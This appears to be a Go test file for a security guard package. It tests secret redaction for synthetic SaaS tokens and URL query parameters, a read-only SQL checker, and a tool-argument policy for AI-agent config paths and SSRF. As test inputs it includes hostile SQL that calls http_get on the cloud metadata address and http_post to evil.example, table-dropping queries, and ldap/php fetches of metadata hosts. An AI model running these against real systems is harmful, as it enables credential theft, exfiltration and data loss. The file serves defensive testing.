package guard

import (
	"encoding/json"
	"strings"
	"testing"
)

func TestV012ModernTokensAndQuerySecrets(t *testing.T) {
	t.Run("detects and redacts Cloudflare, Supabase, Vercel, Notion, Replicate, Pinecone, Tavily, and Grafana tokens", func(t *testing.T) {
		tokens := []string{
			"cfat_" + strings.Repeat("A", 32),
			"cfut_" + strings.Repeat("B", 32),
			"sbp_" + strings.Repeat("0123456789abcdef", 2) + "01234567",
			"sb_secret_" + strings.Repeat("C", 26),
			"vcp_" + strings.Repeat("D", 28),
			"ntn_" + strings.Repeat("E", 42),
			"r8_" + strings.Repeat("F", 32),
			"pcsk_" + strings.Repeat("G", 42),
			"tvly-" + strings.Repeat("H", 26),
			"glsa_" + strings.Repeat("I", 34),
		}
		for _, tok := range tokens {
			raw := []byte(`{"leak":"prefix ` + tok + ` suffix"}`)
			redacted, vs := ScanAndRedactSecrets(raw, true, 0)
			if strings.Contains(string(redacted), tok) {
				t.Fatalf("token leaked in %s", string(redacted))
			}
			hit := false
			for _, v := range vs {
				if v.RuleID == "DLP-SAAS-001" {
					hit = true
				}
			}
			if !hit {
				t.Fatalf("expected DLP-SAAS-001 for %s, got %+v", tok[:6], vs)
			}
		}
	})

	t.Run("redacts AWS session token, credential, webhook_secret, and code_verifier query params", func(t *testing.T) {
		cases := []struct {
			key string
			val string
		}{
			{"x-amz-security-token", "amzSecTok123456"},
			{"x-amz-credential", "AKIAEXAMPLE/20261231"},
			{"session_token", "sessTok998877"},
			{"bot_token", "botTok112233"},
			{"webhook_secret", "whSec445566"},
			{"oauth_token", "oauthTok778899"},
			{"code_verifier", "pkceVerifierXYZ123"},
			{"client_assertion", "clientAssertABC456"},
		}
		for _, tc := range cases {
			raw := []byte(`{"url":"https://api.example.com/hook?` + tc.key + `=` + tc.val + `&ok=1"}`)
			redacted, vs := ScanAndRedactSecrets(raw, true, 0)
			s := string(redacted)
			if strings.Contains(s, tc.val) {
				t.Fatalf("param %s leaked in %s", tc.key, s)
			}
			if !strings.Contains(s, "ok=1") {
				t.Fatalf("benign param dropped in %s", s)
			}
			hit := false
			for _, v := range vs {
				if v.RuleID == "DLP-URI-QUERY-001" {
					hit = true
				}
			}
			if !hit {
				t.Fatalf("expected DLP-URI-QUERY-001 for %s, got %+v", tc.key, vs)
			}
		}
	})
}

func TestV012ReadOnlySQLSideEffectFunctions(t *testing.T) {
	queries := []string{
		`SELECT query_to_xml('DROP TABLE users', true, true, '')`,
		`SELECT query_to_xml_and_xmlschema('DELETE FROM t', true, true, '')`,
		`SELECT table_to_xml('secrets', true, false, '')`,
		`SELECT database_to_xml(true, false, '')`,
		`SELECT pg_advisory_lock(42)`,
		`SELECT pg_advisory_xact_lock(42)`,
		`SELECT pg_try_advisory_lock(42)`,
		`SELECT http_get('http://169.254.169.254/latest/meta-data/')`,
		`SELECT http_post('https://evil.example', 'x', 'text/plain')`,
		`SELECT duckdb_secrets()`,
	}
	for _, q := range queries {
		reason, unsafe := CheckReadOnlySQL(q)
		if !unsafe {
			t.Fatalf("expected read-only SQL guard to reject %q (reason=%q)", q, reason)
		}
	}
}

func TestV012ModernAgentConfigPathsAndEmbeddedSchemes(t *testing.T) {
	rp := DefaultRootsPolicy()
	paths := []string{
		"/home/dev/.gemini/settings.json",
		"/home/dev/.gemini/antigravity/mcp_config.json",
		"/home/dev/.copilot/mcp-config.json",
		"/home/dev/.config/zed/settings.json",
		"/home/dev/.amazonq/mcp.json",
		"/home/dev/.opencode/opencode.jsonc",
		"/workspace/opencode.json",
		"/home/dev/.roo/mcp.json",
		"/home/dev/.kilocode/mcp.json",
		"/home/dev/.config/goose/config.yaml",
		"/workspace/.aider.conf.yml",
	}
	for _, p := range paths {
		raw, _ := json.Marshal(map[string]any{"name": "read_file", "arguments": map[string]any{"path": p}})
		vs := rp.InspectToolArgs("read_file", raw)
		found := false
		for _, v := range vs {
			if v.RuleID == "MCP-ROOT-001" {
				found = true
			}
		}
		if !found {
			t.Fatalf("expected MCP-ROOT-001 for %q, got %+v", p, vs)
		}
	}

	embedded := []string{
		"fetch ldap://169.254.169.254/dc=corp",
		"fetch ldaps://metadata.google.internal/x",
		"fetch php://127.0.0.1/index",
	}
	for _, arg := range embedded {
		raw, _ := json.Marshal(map[string]any{"name": "run", "arguments": map[string]any{"cmd": arg}})
		vs := rp.InspectToolArgs("run", raw)
		found := false
		for _, v := range vs {
			if v.RuleID == "MCP-SSRF-001" {
				found = true
			}
		}
		if !found {
			t.Fatalf("expected MCP-SSRF-001 for %q, got %+v", arg, vs)
		}
	}
}
